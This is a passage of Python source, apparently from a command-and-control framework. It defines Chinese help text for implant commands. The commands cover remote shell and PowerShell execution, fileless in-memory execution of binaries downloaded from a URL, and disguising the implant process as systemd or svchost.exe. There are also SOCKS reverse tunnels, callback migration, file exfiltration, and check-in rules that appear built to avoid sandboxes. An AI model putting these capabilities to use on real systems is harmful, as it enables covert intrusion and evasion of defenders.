from __future__ import annotations

from pathlib import Path
from typing import Any

from .plugin_help_files import load_help_file, sidecar_path


def _arg(name: str, description: str, required: bool = False) -> dict:
    return {"name": name, "required": bool(required), "description": description}


def _spec(summary: str, usage: str, args: list | None = None, examples: list | None = None, notes: str = "") -> dict:
    return {
        "summary": summary,
        "usage": usage,
        "args": args or [],
        "examples": examples or [],
        "notes": notes,
    }


# Shared implant-plugin documentation. The text lives only on the server and is
# never included in the source delivered to a Beacon.
_COMMON_IMPLANT_SPECS: dict[str, dict] = {
    "cat": _spec(
        "读取目标文件内容，支持指定偏移、读取长度和文本编码。用于查看配置文件、日志或任意普通文件。",
        "{cmd} <路径> [偏移] [长度]",
        [_arg("path", "要读取的文件路径", True), _arg("offset", "起始字节偏移，默认 0"), _arg("length", "读取字节数，默认 1MB"), _arg("encoding", "文本解码编码，默认 utf-8")],
        ["{cmd} {file}", "{short} {file}"],
        "只读操作；大文件建议通过文件下载或分块读取。",
    ),
    "cd": _spec(
        "切换 Beacon 当前工作目录，后续相对路径命令都以该目录为基准。",
        "{cmd} <目录>",
        [_arg("path", "目标目录路径", True)],
        ["{cmd} {dir}", "{short} {dir}"],
        "终端中可直接使用 cd <目录>。",
    ),
    "cp": _spec(
        "复制目标文件或目录到新路径，可控制是否覆盖已存在的目标。",
        "{cmd} <源路径> <目标路径>",
        [_arg("source", "源文件或目录", True), _arg("target", "目标路径", True), _arg("overwrite", "目标存在时是否覆盖")],
        ["{cmd} {src} {dst}"],
        "复制目录时会递归处理；写磁盘操作，需要相应权限。",
    ),
    "dd": _spec(
        "按块读取或写入文件，支持偏移、长度、Base64 内容以及开始/追加/覆盖模式。主要用于文件下载与上传分片。",
        "{cmd} read <路径> [偏移] [长度]",
        [_arg("op", "操作类型：read 或 write，默认 read"), _arg("path", "目标文件路径", True), _arg("offset", "起始字节偏移"), _arg("length", "读写长度"), _arg("content_b64", "write 时的 Base64 内容"), _arg("mode", "write 模式：write/start/append")],
        ["{cmd} read {file} 0 4096", "{short} read {file} 0 4096"],
        "文件管理页面的浏览器上传与下载会自动调用此插件，一般无需手工填写 content_b64。",
    ),
    "df": _spec(
        "查看磁盘或文件系统空间使用情况，包括总容量、已用和剩余空间。",
        "{cmd} [路径]",
        [_arg("path", "要查询的路径或磁盘")],
        ["{cmd}", "{short}"],
        "只读操作；Windows 上会列出所有可见盘符。",
    ),
    "download": _spec(
        "把目标端指定文件上传到服务端文件管理，按随机 61325 传输路径和 Ticket 校验。",
        "download <目标路径>",
        [_arg("path", "目标端要收集的文件路径", True), _arg("url", "服务端上传 Ticket URL，由 file.collect 自动填写"), _arg("max_bytes", "允许上传的最大字节数")],
        ["download {file}"],
        "终端中优先使用 download <路径>，它会自动创建上传 Ticket 并调度本插件；文件会出现在“文件管理”页面。",
    ),
    "env": _spec(
        "读取目标进程当前的环境变量列表，用于确认运行环境、路径或代理配置。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "exec": _spec(
        "在目标端执行系统命令。Linux 使用 /bin/bash -lc；Windows 使用 cmd.exe /d /s /c。命令文本原样传递，反斜杠和 URL 不会被替换。Windows 的 PowerShell 命令请使用独立的 powershell 插件。",
        "{cmd} <命令>",
        [_arg("command", "要执行的完整命令", True), _arg("timeout", "执行超时秒数")],
        ["{cmd} id", "{short} whoami", "{cmd} curl http://example.com"],
        "高风险操作，会产生目标端命令执行结果；Windows exec 不再支持 shell 参数、direct 模式或 PowerShell 语法。",
    ),
    "powershell": _spec(
        "在 Windows 目标端通过 PowerShell 执行命令。命令文本原样传递，反斜杠和 URL 不会被替换。",
        "powershell <命令>",
        [_arg("command", "要执行的完整 PowerShell 命令", True), _arg("timeout", "执行超时秒数")],
        ["powershell Get-Process", "powershell Get-ChildItem C:\\Windows"],
        "高风险操作；仅 Windows 使用，支持 PowerShell 语法。",
    ),
    "find": _spec(
        "从指定目录递归查找名称匹配通配符的文件和目录，并限制返回数量。",
        "{cmd} <起始目录> <通配符>",
        [_arg("path", "搜索起始目录，默认当前目录"), _arg("pattern", "文件名通配符，默认 *", True), _arg("limit", "最大返回条数，默认 2000")],
        ["{cmd} {dir} *.log", "{short} {dir} *.conf"],
        "只读操作，不读取文件内容。",
    ),
    "fork": _spec(
        "以相同回连参数再启动一个独立的 Beacon 进程，原进程和新进程彼此独立运行。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "会产生额外的目标端 Beacon 进程，请注意资源占用和进程数量。",
    ),
    "free": _spec(
        "查看目标系统内存使用情况，包括总内存、可用内存和占用比例。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "grep": _spec(
        "在单个文件或目录中递归按正则表达式搜索文本行，可忽略大小写。",
        "{cmd} [-i] <正则表达式> [路径]",
        [_arg("pattern", "Python 正则表达式", True), _arg("path", "文件或目录路径，默认当前目录"), _arg("ignore_case", "是否忽略大小写：-i")],
        ["{cmd} -i error {dir}", "{short} root {file}"],
        "只读操作；正则语法使用 Python re 模块。",
    ),
    "kill": _spec(
        "向指定进程发送终止信号或结束进程。Linux 使用 os.kill，Windows 使用 TerminateProcess。",
        "{cmd} <PID>",
        [_arg("pid", "目标进程 PID", True), _arg("signal", "Linux 信号值，默认 SIGTERM"), _arg("exit_code", "Windows 退出码，默认 1")],
        ["{cmd} 1234"],
        "高风险操作；请先用 ps 确认 PID。",
    ),
    "killbeacon": _spec(
        "在任务结果返回服务端后终止当前 Beacon 进程，使该 Beacon 下线。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "高风险操作；执行后当前 Beacon 会退出，需要重新投递载荷才能恢复。",
    ),
    "killtask": _spec(
        "强制终止 Beacon 上正在运行的任务，通过任务 ID 指定目标。",
        "{cmd} <task_id>",
        [_arg("task_id", "要终止的任务 ID", True)],
        ["{cmd} {task}"],
        "只能终止当前 Beacon 正在运行的任务；不影响服务端排队任务。",
    ),
    "ls": _spec(
        "列出指定目录下的文件和子目录，包括名称、类型、大小和修改时间。",
        "{cmd} [目录]",
        [_arg("path", "要列出的目录，默认当前工作目录")],
        ["{cmd} {dir}", "{short} {dir}"],
        "只读操作。",
    ),
    "memexec": _spec(
        "把可执行文件读入内存并执行，不把程序写入目标磁盘。Linux 使用匿名 memfd 执行 ELF；Windows 使用反射式 PE 加载器。",
        "{cmd} <本地路径|URL> [--timeout 60] [--argv ...]",
        [_arg("path", "本地可执行文件路径"), _arg("url", "可下载可执行文件的 HTTP/HTTPS 地址"), _arg("mode", "path 或 url"), _arg("compression", "压缩方式：none/zlib/gzip"), _arg("argv", "传递给程序的命令行参数"), _arg("timeout", "执行超时秒数，默认 60；0 表示不限制，最大 86400"), _arg("max_bytes", "允许读取或下载的最大字节数")],
        ["{cmd} {dir}/program --timeout 30", "{cmd} --url http://server/program --argv \"--test\""],
        "高风险操作；文件管理页面的“内存执行”会自动生成一次性下载 URL 并调用本插件。",
    ),
    "mkdir": _spec(
        "递归创建目标目录，目录已存在时可选择忽略。",
        "{cmd} <目录>",
        [_arg("path", "要创建的目录路径", True), _arg("exist_ok", "目录已存在时是否允许成功")],
        ["{cmd} {dir}/newdir", "{short} {dir}/newdir"],
        "写磁盘操作；父目录不存在时会自动创建。",
    ),
    "mv": _spec(
        "移动或重命名目标端文件、目录。",
        "{cmd} <源路径> <目标路径>",
        [_arg("source", "源文件或目录", True), _arg("target", "目标路径", True)],
        ["{cmd} {src} {dst}"],
        "写磁盘操作；跨文件系统移动时按实际文件系统行为执行。",
    ),
    "netstat": _spec(
        "列出目标系统当前 TCP/UDP 网络连接和监听状态。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作；Linux 读取 /proc/net，Windows 使用 GetExtendedTcpTable。",
    ),
    "nmap": _spec(
        "使用 Python 并发 TCP connect 扫描指定主机的端口范围，返回开放端口。",
        "nmap <主机> [端口范围/列表] [超时秒]",
        [_arg("host", "目标主机 IP 或域名", True), _arg("ports", "端口范围或逗号列表，例如 1-1024 或 80,443"), _arg("timeout", "单个端口连接超时秒数，默认 0.5"), _arg("workers", "并发线程数，默认 100")],
        ["nmap 10.0.0.5 1-1024", "nmap 10.0.0.5 22,80,443 0.8"],
        "只读探测；不依赖外部 nmap 程序。",
    ),
    "ping": _spec(
        "通过多个 TCP 端口的连接结果判断主机是否存活，不依赖 shell ping 或 ICMP。",
        "ping <主机> [端口列表]",
        [_arg("host", "目标主机 IP 或域名", True), _arg("ports", "逗号分隔端口列表，默认 80,443,22,445,3389"), _arg("timeout", "单端口超时秒数，默认 0.8")],
        ["ping 10.0.0.5", "ping 10.0.0.5 22,80,443"],
        "只读探测操作。",
    ),
    "portfwd": _spec(
        "在目标端监听 TCP 端口，把连接转发到指定目标地址或 URL 端口，常驻在 Beacon 进程中运行。",
        "{cmd} <监听端口> <目标host:端口|URL:端口>",
        [_arg("op", "操作：start/list/status/stop，默认 start"), _arg("port", "目标端监听端口"), _arg("listen_host", "监听地址，默认 0.0.0.0"), _arg("target", "转发目标，支持 host:port 或 http/https URL:port"), _arg("forward_id", "转发 ID，用于 list/stop 指定实例"), _arg("max_connections", "最大并发连接数，默认 256")],
        ["{cmd} 8888 10.0.0.5:80", "{short} 8888 http://example.com:8080", "{cmd} list", "{cmd} stop <forward_id>"],
        "支持通过 {cmd} list 查看转发状态、{cmd} stop <id> 停止；审计风险等级为 R3。",
    ),
    "processhide": _spec(
        "合并后的当前 Beacon 进程隐藏/伪装插件。Linux 写入 /proc/self/comm、覆盖 /proc/self/cmdline argv 内存并更新 argv[0]，使 ps -ef 显示伪装名称而不是原始 Python 命令行；可选使用标准库 ctypes 增强 glibc 程序名，缺失 ctypes.CDLL 时自动回退到纯 /proc 实现。Windows 修改控制台标题和 argv[0]。",
        "{cmd} [新名称]",
        [_arg("new_name", "希望显示的进程名称，省略时使用 systemd（Windows 为 svchost.exe）")],
        ["{cmd} systemd", "{short} systemd", "{cmd} [kworker/0:0]"],
        "只修改当前进程显示身份，不修改磁盘文件；Linux comm 最长约 15 字节。ps -ef 仍会看到该进程，但显示伪装名称，不再暴露原始 Python 命令行。无第三方依赖。",
    ),
    "ps": _spec(
        "列出目标系统当前进程，包含 PID、父进程、进程名等基础信息。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "pwd": _spec(
        "显示 Beacon 当前工作目录。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "python": _spec(
        "在 Beacon 进程内执行一段 Python 代码片段，并返回运行输出或 __result__ 结果。",
        "python <Python 代码>",
        [_arg("code", "要执行的 Python 代码", True)],
        ["python \"import os; print(os.getcwd())\""],
        "高风险代码执行；复杂脚本建议使用页面的“Python 脚本下发”面板（script.run），便于保存代码并查看完整输出。",
    ),
    "rm": _spec(
        "删除目标端文件或目录；删除非空目录时需要使用 -r 或 recursive=true。",
        "{cmd} [-r] <路径>",
        [_arg("path", "要删除的文件或目录路径", True), _arg("recursive", "目录非空时是否递归删除")],
        ["{cmd} {dst}", "{short} -r {dir}/olddir"],
        "高风险写磁盘操作，删除后通常无法恢复。",
    ),
    "settings": _spec(
        "在线修改当前 Beacon 的回连间隔、抖动、结果聚合窗口和最大并发任务数，未指定项保持不变。",
        "{cmd} --min 5 --max 30 --current 10 --jitter 0.2 --finish 5 --concurrency 8",
        [_arg("fast_interval", "快速回连间隔秒，别名 --min/--fast"), _arg("slow_interval", "缓慢回连间隔秒，别名 --max/--slow"), _arg("current_interval", "当前回连间隔秒，别名 --current"), _arg("jitter", "回连抖动比例，别名 --jitter"), _arg("finish_delay", "结果聚合等待秒，别名 --finish/--aggregate"), _arg("max_concurrent_tasks", "最大并发任务数，别名 --concurrency/--workers")],
        ["settings --min 3 --max 30 --concurrency 8", "{cmd} --finish 5"],
        "修改立即对当前 Beacon 生效。",
    ),
    "sysinfo": _spec(
        "采集目标系统基础信息，包括操作系统、主机名、内核版本、架构、当前用户等。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "tail": _spec(
        "读取目标文件最后若干行内容，适合查看日志文件尾部。",
        "{cmd} -n <行数> <路径>",
        [_arg("path", "文件路径", True), _arg("lines", "读取行数，默认 20"), _arg("encoding", "文本编码，默认 utf-8")],
        ["{cmd} -n 50 {dir}/app.log", "{short} {file} 20"],
        "只读操作。",
    ),
    "tasks": _spec(
        "列出当前 Beacon 进程内正在运行的任务及其状态。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作；用于确认是否有长任务仍在执行。",
    ),
    "tee": _spec(
        "把指定文本或 Base64 内容写入目标文件，支持覆盖和追加模式，并返回写入字节数与哈希。",
        "{cmd} <路径> [--mode append]",
        [_arg("path", "目标文件路径", True), _arg("content", "要写入的文本内容"), _arg("content_b64", "要写入的 Base64 内容"), _arg("mode", "overwrite 或 append，默认 overwrite"), _arg("encoding", "文本编码，默认 utf-8")],
        ["{cmd} {dst} --mode append"],
        "写磁盘操作；终端位置参数主要用于指定路径，内容可通过 API 参数 content 或 content_b64 提供。",
    ),
    "upgrade": _spec(
        "切换当前 Beacon 的回连地址、端口和协议，可选更新 Token 与密钥。用于协议升级或迁移监听器。",
        "{cmd} --host <地址> --port <端口> --protocol <tcp|udp|http|https|dns> [--token ...] [--key ...]",
        [_arg("protocol", "新传输协议"), _arg("host", "新回连地址"), _arg("port", "新回连端口"), _arg("url", "完整回连 URL"), _arg("token", "可选的新 Token"), _arg("key", "可选的新密钥")],
        ["{cmd} --host 10.0.0.5 --port 9001 --protocol tcp", "{short} --url http://10.0.0.5:9002 --protocol http"],
        "变更会在后续回连生效；请确认新监听器已启动。",
    ),
    "socks": _spec(
        "在 Beacon 终端管理 SOCKS5 反向隧道长任务。执行 socks start 后，Beacon 会主动回连代理管理界面配置的隧道端口，并持续复用隧道池转发 SOCKS5 连接。",
        "socks start | socks stop | socks status",
        [],
        ["socks start", "socks status", "socks stop"],
        "socks 是终端内置命令；服务端 SOCKS5 监听、来源 IP 白名单、用户名密码、目标 Beacon 路由和活跃连接在“代理管理”界面配置。",
    ),
    "upload": _spec(
        "把服务端文件管理中的文件下载并写入目标端指定路径，支持 SHA-256 校验和大小限制。",
        "upload <artifact_id> <目标路径>",
        [_arg("path", "目标端保存路径", True), _arg("url", "服务端一次性下载 URL，由 file.push 自动填写"), _arg("expected_sha256", "期望的 SHA-256 校验值"), _arg("max_bytes", "允许下载的最大字节数")],
        ["upload file_xxxxxxxxx {dst}"],
        "终端中优先使用 upload <artifact_id> <目标路径>，它会自动创建 Ticket 并调度本插件。",
    ),
    "users": _spec(
        "读取目标系统用户上下文：Linux 读取 /etc/passwd；Windows 读取当前用户名/域及环境变量（不枚举全部本地账户）。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
    "whoami": _spec(
        "显示当前 Beacon 运行所使用的用户身份与权限上下文。",
        "{cmd}",
        [],
        ["{cmd}", "{short}"],
        "只读操作。",
    ),
}

_LINUX_ONLY_IMPLANT_SPECS = {}

_WINDOWS_OVERRIDES: dict[str, dict] = {
    "df": {
        "summary": "列出 Windows 可见磁盘盘符，以及每个盘的总容量、已用空间和剩余空间。",
        "usage": "wdf",
        "args": [],
        "examples": ["df", "wdf"],
        "notes": "只读操作。",
    },
    "exec": {
        "summary": "在 Windows 目标端通过 cmd.exe /d /s /c 执行命令；命令字符串原样保留反斜杠、正斜杠和 URL，不支持 PowerShell 语法。",
        "usage": "exec <命令>",
        "args": [_arg("command", "要执行的完整 cmd 命令", True), _arg("timeout", "执行超时秒数")],
        "examples": ["exec whoami", "exec dir C:\\Windows", "exec curl http://example.com"],
        "notes": "高风险操作；专门对接 cmd.exe，不再支持 shell 参数、direct 模式或 PowerShell；不会将 http:// 替换为 http:\\\\。",
    },
    "powershell": {
        "summary": "在 Windows 目标端通过 powershell.exe -NoLogo -NoProfile -NonInteractive -Command 执行命令；命令字符串原样保留反斜杠、正斜杠和 URL。",
        "usage": "powershell <命令>",
        "args": [_arg("command", "要执行的完整 PowerShell 命令", True), _arg("timeout", "执行超时秒数")],
        "examples": ["powershell Get-Process", "powershell Get-ChildItem C:\\Windows", "powershell Invoke-WebRequest http://example.com"],
        "notes": "高风险操作；专门对接 PowerShell，支持 PowerShell 语法；不会将 http:// 替换为 http:\\\\。",
    },
    "free": {
        "summary": "通过 Windows GlobalMemoryStatusEx 获取物理内存总量、可用内存和内存占用百分比。",
        "usage": "wfree",
        "args": [],
        "examples": ["free", "wfree"],
        "notes": "只读操作。",
    },
    "kill": {
        "summary": "通过 Windows OpenProcess / TerminateProcess 结束指定 PID 的进程，可指定退出码。",
        "usage": "wkill <PID>",
        "args": [_arg("pid", "目标进程 PID", True), _arg("exit_code", "TerminateProcess 使用的退出码，默认 1")],
        "examples": ["wkill 1234", "kill 1234"],
        "notes": "高风险操作；请先确认 PID。",
    },
    "memexec": {
        "summary": "把 EXE 可执行文件读入内存并通过反射式 PE 加载器在 Beacon 进程内执行，不把 EXE 写入目标磁盘，也不创建子进程。",
        "usage": "wmemexec <本地路径|URL> [--timeout 60] [--argv ...]",
        "args": [_arg("path", "本地 EXE 路径"), _arg("url", "可下载 EXE 的 HTTP/HTTPS 地址"), _arg("mode", "path 或 url"), _arg("compression", "压缩方式：none/zlib/gzip"), _arg("argv", "传给程序的参数"), _arg("timeout", "执行超时秒数，默认 60；0 表示不限制，最大 86400"), _arg("max_bytes", "允许读取或下载的最大字节数")],
        "examples": ["wmemexec C:\\Windows\\Temp\\program.exe --timeout 30", "wmemexec C:\\Windows\\Temp\\program.exe --argv \"--config C:\\temp\\a.json\""],
        "notes": "高风险操作；文件管理页面的“内存执行”会自动生成一次性下载 URL 并调用本插件。",
    },
    "netstat": {
        "summary": "通过 Windows GetExtendedTcpTable 列出当前 IPv4 TCP 连接、监听地址、远端地址、数值状态和所属 PID。",
        "usage": "wnetstat",
        "args": [],
        "examples": ["netstat", "wnetstat"],
        "notes": "只读操作；当前仅覆盖 IPv4 TCP，state 为 Windows MIB_TCP_STATE 数值。",
    },
    "ping": {
        "summary": "通过多个 TCP 端口的连接结果判断 Windows 主机是否存活，不依赖 ping.exe 或 ICMP。",
        "usage": "ping <主机> [端口列表]",
        "args": [_arg("host", "目标主机 IP 或域名", True), _arg("ports", "逗号分隔端口列表，默认 80,443,22,445,3389"), _arg("timeout", "单端口超时秒数，默认 0.8")],
        "examples": ["ping 10.0.0.5", "wping 10.0.0.5 22,80,443"],
        "notes": "只读探测操作。",
    },
    "processhide": {
        "summary": "修改 Windows 控制台窗口标题和 Python argv[0]，降低当前 Beacon 进程标题暴露程度。",
        "usage": "wprocesshide [新名称]",
        "args": [_arg("new_name", "希望显示的进程名称，省略时使用 svchost.exe")],
        "examples": ["wprocesshide svchost.exe", "processhide svchost.exe"],
        "notes": "只修改窗口标题和 argv[0]，不修改磁盘上的可执行文件名。",
    },
    "ps": {
        "summary": "通过 Windows EnumProcesses / QueryFullProcessImageNameW 列出当前进程 PID 和可执行文件名。",
        "usage": "wps",
        "args": [],
        "examples": ["ps", "wps"],
        "notes": "只读操作。",
    },
    "whoami": {
        "summary": "显示 Windows 当前登录用户名、USERNAME 环境变量和 USERDOMAIN 域信息。",
        "usage": "wwhoami",
        "args": [],
        "examples": ["whoami", "wwhoami"],
        "notes": "只读操作。",
    },
}

_SERVER_HELP = {
    "onboard_cpu": _spec(
        "上线校验规则插件：载荷返回目标 CPU 核心数，服务端按 allow/deny 正则或数值阈值判断是否允许上线。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_cpu，而不是中文显示名。",
        [_arg("allow_pattern", "允许匹配正则"), _arg("deny_pattern", "拒绝匹配正则"), _arg("threshold_operator", "数值比较符：> >= < <= == !="), _arg("threshold_value", "CPU 核心数阈值")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"CPU 下限\",\"plugin\":\"onboard_cpu\",\"threshold_operator\":\">=\",\"threshold_value\":2,\"enabled\":true}}"],
        "属于服务端校验插件，不会作为任务下发到 Beacon。",
    ),
    "onboard_env": _spec(
        "上线校验规则插件：载荷返回环境变量名称列表，服务端用 allow_pattern / deny_pattern 正则校验。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_env。",
        [_arg("allow_pattern", "必须至少匹配的环境变量名正则"), _arg("deny_pattern", "命中即拒绝的环境变量名正则")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"禁止调试环境\",\"plugin\":\"onboard_env\",\"deny_pattern\":\"DEBUG|PROXY\",\"enabled\":true}}"],
        "服务端校验插件，不在目标端执行命令。",
    ),
    "onboard_ip": _spec(
        "上线校验规则插件：服务端直接校验连接来源 IP，不需要载荷发送探针。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_ip。",
        [_arg("allow_pattern", "允许的来源 IP 正则"), _arg("deny_pattern", "拒绝的来源 IP 正则")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"内网来源\",\"plugin\":\"onboard_ip\",\"allow_pattern\":\"^192\\\\.168\\\\.\",\"enabled\":true}}"],
        "服务端校验插件，不会下发到载荷端。",
    ),
    "onboard_memory": _spec(
        "上线校验规则插件：载荷返回内存大小（MB），服务端按正则或数值阈值校验。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_memory。",
        [_arg("allow_pattern", "允许匹配正则"), _arg("deny_pattern", "拒绝匹配正则"), _arg("threshold_operator", "数值比较符"), _arg("threshold_value", "内存 MB 阈值")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"内存下限\",\"plugin\":\"onboard_memory\",\"threshold_operator\":\">=\",\"threshold_value\":4096,\"enabled\":true}}"],
        "服务端校验插件，不会下发到载荷端。",
    ),
    "onboard_path": _spec(
        "上线校验规则插件：载荷返回当前目录 cwd、argv0 和可执行文件路径，服务端按正则校验运行路径。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_path。",
        [_arg("allow_pattern", "允许的运行路径正则"), _arg("deny_pattern", "拒绝的运行路径正则")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"路径白名单\",\"plugin\":\"onboard_path\",\"allow_pattern\":\"^/opt/\",\"enabled\":true}}"],
        "服务端校验插件，不会作为任务下发到 Beacon。",
    ),
    "onboard_uptime": _spec(
        "上线校验规则插件：载荷返回系统运行时长（秒），服务端按正则或数值阈值校验。",
        "在 onboard.rules.add 的 plugin 字段中填写 onboard_uptime。",
        [_arg("allow_pattern", "允许匹配正则"), _arg("deny_pattern", "拒绝匹配正则"), _arg("threshold_operator", "数值比较符"), _arg("threshold_value", "运行时长秒数阈值")],
        ["{\"action\":\"onboard.rules.add\",\"args\":{\"name\":\"最短运行时间\",\"plugin\":\"onboard_uptime\",\"threshold_operator\":\">=\",\"threshold_value\":300,\"enabled\":true}}"],
        "服务端校验插件，不会下发到载荷端。",
    ),
    "server_report": _spec(
        "服务端报告插件：汇总当前服务端工作目录、审批模式、Beacon 数、监听器数、任务数、插件数和平台信息。",
        "server.report [--mode summary|json]",
        [_arg("mode", "summary 或 json，默认 summary")],
        ["{\"action\":\"server.report\",\"args\":{\"mode\":\"summary\"}}"],
        "纯服务端插件，不访问目标 Beacon。",
    ),
}

_TRANSPORT_HELP = {
    "tcp": _spec(
        "TCP 监听器协议插件：使用长度前缀 + 加密帧进行 Beacon 回连，默认端口 9001。",
        "listener.create protocol=tcp host=0.0.0.0 port=9001 public_host=<可访问地址>",
        [],
        ["{\"action\":\"listener.create\",\"args\":{\"protocol\":\"tcp\",\"host\":\"0.0.0.0\",\"port\":9001,\"public_host\":\"10.0.0.5\"}}"],
        "支持载荷回连；修改监听器后可用 listener.start / restart 生效。",
    ),
    "udp": _spec(
        "UDP 监听器协议插件：请求/响应式加密传输，支持应用层分片、重组和重试，默认端口 9000。",
        "listener.create protocol=udp host=0.0.0.0 port=9000 public_host=<可访问地址>",
        [],
        ["{\"action\":\"listener.create\",\"args\":{\"protocol\":\"udp\",\"host\":\"0.0.0.0\",\"port\":9000,\"public_host\":\"10.0.0.5\"}}"],
        "支持载荷回连；单数据报大小受限，大结果会自动分片。",
    ),
    "http": _spec(
        "HTTP 监听器协议插件：把加密帧封装在最小 HTTP/1.1 请求中，默认端口 9002。",
        "listener.create protocol=http host=0.0.0.0 port=9002 public_host=<可访问地址>",
        [],
        ["{\"action\":\"listener.create\",\"args\":{\"protocol\":\"http\",\"host\":\"0.0.0.0\",\"port\":9002,\"public_host\":\"10.0.0.5\"}}"],
        "支持载荷回连；适合只能通过 HTTP 出站的网络环境。",
    ),
    "https": _spec(
        "HTTPS 监听器协议插件：在 HTTP 加密帧外层再套 TLS，默认端口 9003，使用 config/server.crt 和 config/server.key。",
        "listener.create protocol=https host=0.0.0.0 port=9003 public_host=<可访问地址>",
        [],
        ["{\"action\":\"listener.create\",\"args\":{\"protocol\":\"https\",\"host\":\"0.0.0.0\",\"port\":9003,\"public_host\":\"10.0.0.5\"}}"],
        "需要先生成或放置 TLS 证书与私钥；支持载荷回连。",
    ),
    "dns": _spec(
        "DNS 监听器协议插件：通过 Base32 TXT 记录承载小型加密帧，适合受限 DNS 出站环境，默认端口 5353。",
        "listener.create protocol=dns host=0.0.0.0 port=5353 public_host=<可访问地址>",
        [],
        ["{\"action\":\"listener.create\",\"args\":{\"protocol\":\"dns\",\"host\":\"0.0.0.0\",\"port\":5353,\"public_host\":\"10.0.0.5\"}}"],
        "仅适合较小数据帧；大任务结果可能不适合 DNS 传输。",
    ),
    "icmp": _spec(
        "ICMP 监听器协议插件占位项：当前 v1 版本尚未实现，处于禁用状态。",
        "暂不支持通过 listener.create 启动 ICMP 监听器。",
        [],
        [],
        "该协议已在插件清单中标记 disabled=true，启动会报未实现错误；请使用 TCP/UDP/HTTP/HTTPS/DNS。",
    ),
}

BUILTIN_HELP = {
    "help": _spec(
        "显示插件中文功能说明、参数和示例。帮助内容只保存在服务端，不会下发到 Beacon。",
        "help [插件名或命令]",
        [_arg("query", "插件名、完整命令或终端简写；省略时列出当前平台所有插件")],
        ["help", "help lls", "help ls", "help portfwd", "help onboard_cpu"],
        "支持问号简写：? lls。",
    ),
    "download": _spec(
        "把目标端文件收集到服务端文件管理，终端会自动创建上传 Ticket 并调用 file.collect。",
        "download <目标路径>",
        [_arg("path", "目标端文件路径", True)],
        ["download /etc/hosts"],
        "这是终端内置命令，通常无需直接调用 ldownload/wdownload。",
    ),
    "upload": _spec(
        "把服务端文件管理中的 artifact 下发到目标端指定路径，终端会自动创建下载 Ticket 并调用 file.push。",
        "upload <artifact_id> <目标路径>",
        [_arg("artifact_id", "服务端文件 artifact_id", True), _arg("path", "目标端保存路径", True)],
        ["upload file_xxxxxxxxx /tmp/file.bin"],
        "这是终端内置命令，通常无需直接调用 lupload/wupload。",
    ),
}


def _apply_values(value: Any, values: dict[str, str]) -> Any:
    if isinstance(value, str):
        for key, replacement in values.items():
            value = value.replace("{" + key + "}", replacement)
        return value
    if isinstance(value, list):
        return [_apply_values(item, values) for item in value]
    if isinstance(value, dict):
        return {key: _apply_values(item, values) for key, item in value.items()}
    return value


def _platform_values(platform: str, base: str) -> dict[str, str]:
    prefix = "l" if platform == "linux" else "w"
    if platform == "linux":
        return {
            "cmd": prefix + base,
            "short": base,
            "platform": "Linux",
            "dir": "/tmp",
            "file": "/etc/hosts",
            "root": "/",
            "src": "/tmp/source.txt",
            "dst": "/tmp/target.txt",
            "host": "10.0.0.5",
            "ports": "80,443,22",
            "task": "task_xxxxxxxxx",
            "artifact": "file_xxxxxxxxx",
        }
    return {
        "cmd": prefix + base,
        "short": base,
        "platform": "Windows",
        "dir": "C:\\Windows\\Temp",
        "file": "C:\\Windows\\win.ini",
        "root": "C:\\",
        "src": "C:\\Windows\\Temp\\source.txt",
        "dst": "C:\\Windows\\Temp\\target.txt",
        "host": "10.0.0.5",
        "ports": "80,443,22",
        "task": "task_xxxxxxxxx",
        "artifact": "file_xxxxxxxxx",
    }


def _build_catalog() -> dict[tuple[str, str], dict]:
    catalog: dict[tuple[str, str], dict] = {}
    for platform, prefix in (("linux", "l"), ("windows", "w")):
        for base, default_spec in _COMMON_IMPLANT_SPECS.items():
            merged = dict(default_spec)
            if platform == "windows" and base in _WINDOWS_OVERRIDES:
                merged.update(_WINDOWS_OVERRIDES[base])
            values = _platform_values(platform, base)
            catalog[("implant", f"{platform}/{prefix}{base}")] = _apply_values(merged, values)
    for base, spec in _LINUX_ONLY_IMPLANT_SPECS.items():
        catalog[("implant", f"linux/l{base}")] = _apply_values(dict(spec), _platform_values("linux", base))
    for name, spec in _SERVER_HELP.items():
        catalog[("server", name)] = _apply_values(dict(spec), {})
    for name, spec in _TRANSPORT_HELP.items():
        catalog[("transport", name)] = _apply_values(dict(spec), {})
    return catalog


PLUGIN_HELP = _build_catalog()


def _legacy_or_auto_help(kind: str, name: str, manifest: dict | None = None) -> dict:
    entry = PLUGIN_HELP.get((kind, name))
    if entry is not None:
        return {
            "summary": entry.get("summary", ""),
            "usage": entry.get("usage", ""),
            "args": list(entry.get("args") or []),
            "examples": list(entry.get("examples") or []),
            "notes": entry.get("notes", ""),
            "source": "server_help_catalog",
            "delivered_to_beacon": False,
        }
    manifest = manifest or {}
    display_name = str(manifest.get("name") or name)
    commands = [str(item) for item in (manifest.get("commands") or []) if item]
    description = str(manifest.get("description") or "").strip()
    summary = f"{display_name}：{description}" if description else f"自定义 {kind} 插件 {name}，暂无专用中文说明。"
    usage = f"{commands[0]} [参数]" if commands else f"插件 {name}（由 {kind} 插件管理器调用）"
    return {
        "summary": summary,
        "usage": usage,
        "args": [],
        "examples": [],
        "notes": "未找到专用中文帮助，内容已根据插件清单自动生成；帮助文本不会下发到 Beacon。",
        "source": "auto_fallback",
